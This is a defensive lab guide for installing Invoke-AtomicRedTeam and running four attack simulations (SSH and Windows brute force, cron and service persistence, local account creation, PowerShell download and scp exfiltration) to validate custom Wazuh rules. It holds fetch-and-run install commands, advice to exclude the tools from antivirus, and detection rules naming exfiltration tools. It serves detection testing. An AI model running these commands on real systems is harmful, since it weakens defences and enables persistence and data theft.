Atomic Red Team Testing Guide
Installing Invoke-AtomicRedTeam on Windows and Linux, and validating four custom Wazuh detection rules
# 1. Purpose
This guide explains how to install the Invoke-AtomicRedTeam framework on both a Windows endpoint and a Linux endpoint, and how to run a focused set of four atomic tests that reproduce the behaviors your custom Wazuh rules are written to detect. Each use case lists the MITRE ATT&CK technique, the Wazuh rule IDs it validates, the exact commands to run on each operating system, and the alert you should expect to see once the test fires.
⚠ > **Warning:** Run every test below only on an isolated lab/test system (a VM or sandboxed host), never on production infrastructure. Several tests create local accounts, services, or cron jobs, or temporarily disable endpoint protection prompts — always execute the matching cleanup command afterward.
# 2. Installing Invoke-AtomicRedTeam
Invoke-AtomicRedTeam is a PowerShell module maintained by Red Canary. It runs natively on Windows and, with PowerShell Core installed first, on Linux as well. The atomic tests themselves (the “atomics” library) are downloaded separately and are the same YAML-defined procedures on every platform.
## 2.1 Windows installation
Open an elevated PowerShell prompt (Run as Administrator) and run:
```powershell
Set-ExecutionPolicy -Scope Process -ExecutionPolicy Bypass -Force
IEX (IWR 'https://raw.githubusercontent.com/redcanaryco/invoke-atomicredteam/master/install-atomicredteam.ps1' -UseBasicParsing)
Install-AtomicRedTeam -getAtomics -Force
```
This installs the framework and the atomics library under C:\AtomicRedTeam. Then import the module in every new PowerShell session:
```powershell
Import-Module "C:\AtomicRedTeam\invoke-atomicredteam\Invoke-AtomicRedTeam.psd1" -Force
```
⚠ Windows Defender / your EDR will likely flag files in the atomics library as malicious — this is expected, since they are real attacker tooling and test payloads. Add C:\AtomicRedTeam as an exclusion on the lab machine only, or allow the specific alert.
## 2.2 Linux installation
On Linux, Invoke-AtomicRedTeam runs under PowerShell Core (pwsh), which must be installed first.
Debian/Ubuntu:
```powershell
sudo apt-get update
sudo apt-get install -y wget apt-transport-https software-properties-common
wget https://packages.microsoft.com/config/ubuntu/$(lsb_release -rs)/packages-microsoft-prod.deb -O packages-microsoft-prod.deb
sudo dpkg -i packages-microsoft-prod.deb
sudo apt-get update && sudo apt-get install -y powershell
```
RHEL/CentOS:
```powershell
sudo rpm -Uvh https://packages.microsoft.com/config/rhel/8/packages-microsoft-prod.rpm
sudo yum install -y powershell
```
Once pwsh is installed, start it and install the framework exactly as on Windows:
```powershell
pwsh
Set-ExecutionPolicy -Scope Process -ExecutionPolicy Bypass -Force
IEX (IWR 'https://raw.githubusercontent.com/redcanaryco/invoke-atomicredteam/master/install-atomicredteam.ps1' -UseBasicParsing)
Install-AtomicRedTeam -getAtomics -Force
Import-Module "~/AtomicRedTeam/invoke-atomicredteam/Invoke-AtomicRedTeam.psd1" -Force
```
On Linux/macOS the framework installs under ~/AtomicRedTeam instead of C:\AtomicRedTeam.
## 2.3 Verifying the installation
On either OS, confirm the module loaded and a technique is recognized:
```powershell
Invoke-AtomicTest T1059.001 -ShowDetailsBrief
```
This should list the atomic tests available for that technique on the current platform without running anything.
## 2.4 Running and cleaning up a test
Every atomic test follows the same three-part pattern — install prerequisites, execute, then revert:
```powershell
Invoke-AtomicTest <TechniqueID> -TestNumbers <N> -GetPrereqs   # one-time, if the test needs it
Invoke-AtomicTest <TechniqueID> -TestNumbers <N>               # runs the attack commands
Invoke-AtomicTest <TechniqueID> -TestNumbers <N> -Cleanup      # reverts the change
```
# 3. Testing Workflow
Each use case below follows the same loop: install the test's prerequisites, run the attack command on the matching machine, confirm the Wazuh alert fires, then clean up.

<img width="566" height="141" alt="image" src="https://github.com/user-attachments/assets/97c2fb28-489f-42fe-a0a4-5ec5e5bb597a" />


# 4. Use Cases
The four use cases below were selected to exercise both machines against a representative slice of the rule set you provided: credential brute-forcing, persistence, suspicious account/logon activity, and scripted download / data exfiltration.
## Use Case 1 — Brute-Force Authentication (T1110 / T1110.001)
### Linux — generate repeated SSH authentication failures
Run from any other host that can reach the Linux target over SSH (the “attacker” side of the test):
```powershell
Invoke-AtomicTest T1110.004 -TestNumbers 1 -GetPrereqs
Invoke-AtomicTest T1110.004 -TestNumbers 1
```
This installs sshpass and attempts a list of username/password combinations over SSH against the target, generating the repeated auth failures that rules 100100 and 100115 count (SIDs 5760 / 5710).
### Windows — generate repeated logon failures
On the Windows target itself, in an ordinary (non-elevated) PowerShell window, run:
```powershell
1..6 | ForEach-Object {
  cmd /c "runas /user:localtestuser WrongPassword123! cmd" 2>$null
  Start-Sleep -Seconds 2
}
```
Each failed attempt logs Event ID 4625. Six failures inside two minutes from the same source trip rule 100201 (and 100200 for each individual failure).
⚠ Expected result: Wazuh alerts level 10 “SSH brute force from $(srcip)” / “Windows brute force” within ~2 minutes of starting each test.
## Use Case 2 — Persistence (T1053.003 / T1543.003)
### Linux — cron persistence
```powershell
Invoke-AtomicTest T1053.003 -TestNumbers 2
# cleanup:
Invoke-AtomicTest T1053.003 -TestNumbers 2 -Cleanup
```
This drops a script into /etc/cron.hourly, /etc/cron.daily, /etc/cron.monthly and /etc/cron.weekly — exactly the kind of write that your audit.key = persistence_cron rule (100120) is watching for.
### Windows — new service installation
```powershell
Invoke-AtomicTest T1543.003 -TestNumbers 2 -GetPrereqs
Invoke-AtomicTest T1543.003 -TestNumbers 2
# cleanup:
Invoke-AtomicTest T1543.003 -TestNumbers 2 -Cleanup
```
This creates and starts a local service named AtomicTestService_CMD, generating Event ID 7045, which rule 100205 matches.
⚠ Expected result: level 11 “Cron persistence” alert on Linux; level 9 “New service installed” alert on Windows.
## Use Case 3 — Suspicious Account & Logon Activity (T1136.001 / T1078)
### Windows — create a new local account
```powershell
Invoke-AtomicTest T1136.001 -TestNumbers 4
# cleanup:
Invoke-AtomicTest T1136.001 -TestNumbers 4 -Cleanup
```
This runs “net user” to create a local account from the command prompt, generating Event ID 4720, which rule 100203 matches directly.
### Linux — successful login immediately after a brute force
Rule 100102 is a correlation rule: it only fires when a successful SSH login (SID 5715) follows a match of rule 100100 (brute force) from the same source IP within 300 seconds. After running the Use Case 1 Linux brute-force test above, immediately log in once with the correct credentials:
```powershell
ssh labuser@<linux-target-ip>
# enter the correct password when prompted
```
⚠ Expected result: level 8 “New local user account created” alert on Windows; level 14 “SSH login SUCCESS after brute force” alert on Linux (this one only fires if the login happens inside the 5-minute correlation window).
## Use Case 4 — Scripted Download Activity & Data Exfiltration (T1059.001 / T1105 / T1048)
### Windows — PowerShell download cradle
Ensure PowerShell Module Logging and Script Block Logging are enabled via Group Policy (Administrative Templates → Windows Components → Windows PowerShell) so Event IDs 4103/4104 are generated, then run:
```powershell
powershell -Command "Invoke-WebRequest -Uri 'https://example.com' -UseBasicParsing | Out-Null"
```
A single line does double duty here: the module-logging record (Event ID 4103) contains the cmdlet name Invoke-WebRequest, matching rule 100206, and the script-block record (Event ID 4104) contains the literal URL https://example.com, matching rule 100207.
### Linux — exfiltration via a built-in transfer tool
Rule 100114 fires on execution of a binary named exactly rclone, scp, nc, ncat, ftp, or sftp (via auditd, audit.key = audit_command). From the Linux target, copy a harmless file to any reachable host you control (or back to the attacker host used in Use Case 1):
```powershell
scp /etc/hostname labuser@<remote-host>:/tmp/exfil-test.txt
```
If no second host is available, running the Atomic Red Team exfiltration test over SSH produces the same scp/ssh execution pattern:
```powershell
Invoke-AtomicTest T1048 -TestNumbers 1
```
⚠ Expected result: level 10 “Suspicious PowerShell download command” and level 7 “script block containing a suspicious URL” alerts on Windows; level 9 “Possible exfil tool” alert on Linux.
# 5. After Testing
Run every “-Cleanup” command listed above to remove test accounts, services, and cron entries.
Remove any Windows Defender / EDR exclusion you added for C:\AtomicRedTeam once testing is finished.
Confirm each Wazuh alert in the dashboard (or ossec.log) before moving to the next use case, and note the alert ID, level, and timestamp for your test report.

| Wazuh rules | 100100, 100115 (Linux — SSH, 6 failures / 120s)  •  100200, 100201 (Windows — logon, 6 failures / 120s) |
| --- | --- |
| ATT&CK technique | T1110 / T1110.001 — Brute Force: Password Guessing |

| Wazuh rules | 100120 (Linux — cron persistence)  •  100205 (Windows — new service installed, Event ID 7045) |
| --- | --- |
| ATT&CK technique | T1053.003 — Scheduled Task/Job: Cron   /   T1543.003 — Create or Modify System Process: Windows Service |

| Wazuh rules | 100203 (Windows — new local user, Event ID 4720)  •  100102 (Linux — successful login right after a brute force) |
| --- | --- |
| ATT&CK technique | T1136.001 — Create Account: Local Account   /   T1078 — Valid Accounts |

| Wazuh rules | 100206, 100207 (Windows — PowerShell module/script-block logging)  •  100114 (Linux — exfil tool execution) |
| --- | --- |
| ATT&CK technique | T1059.001 / T1105 — PowerShell, Ingress Tool Transfer   /   T1048 — Exfiltration Over Alternative Protocol |
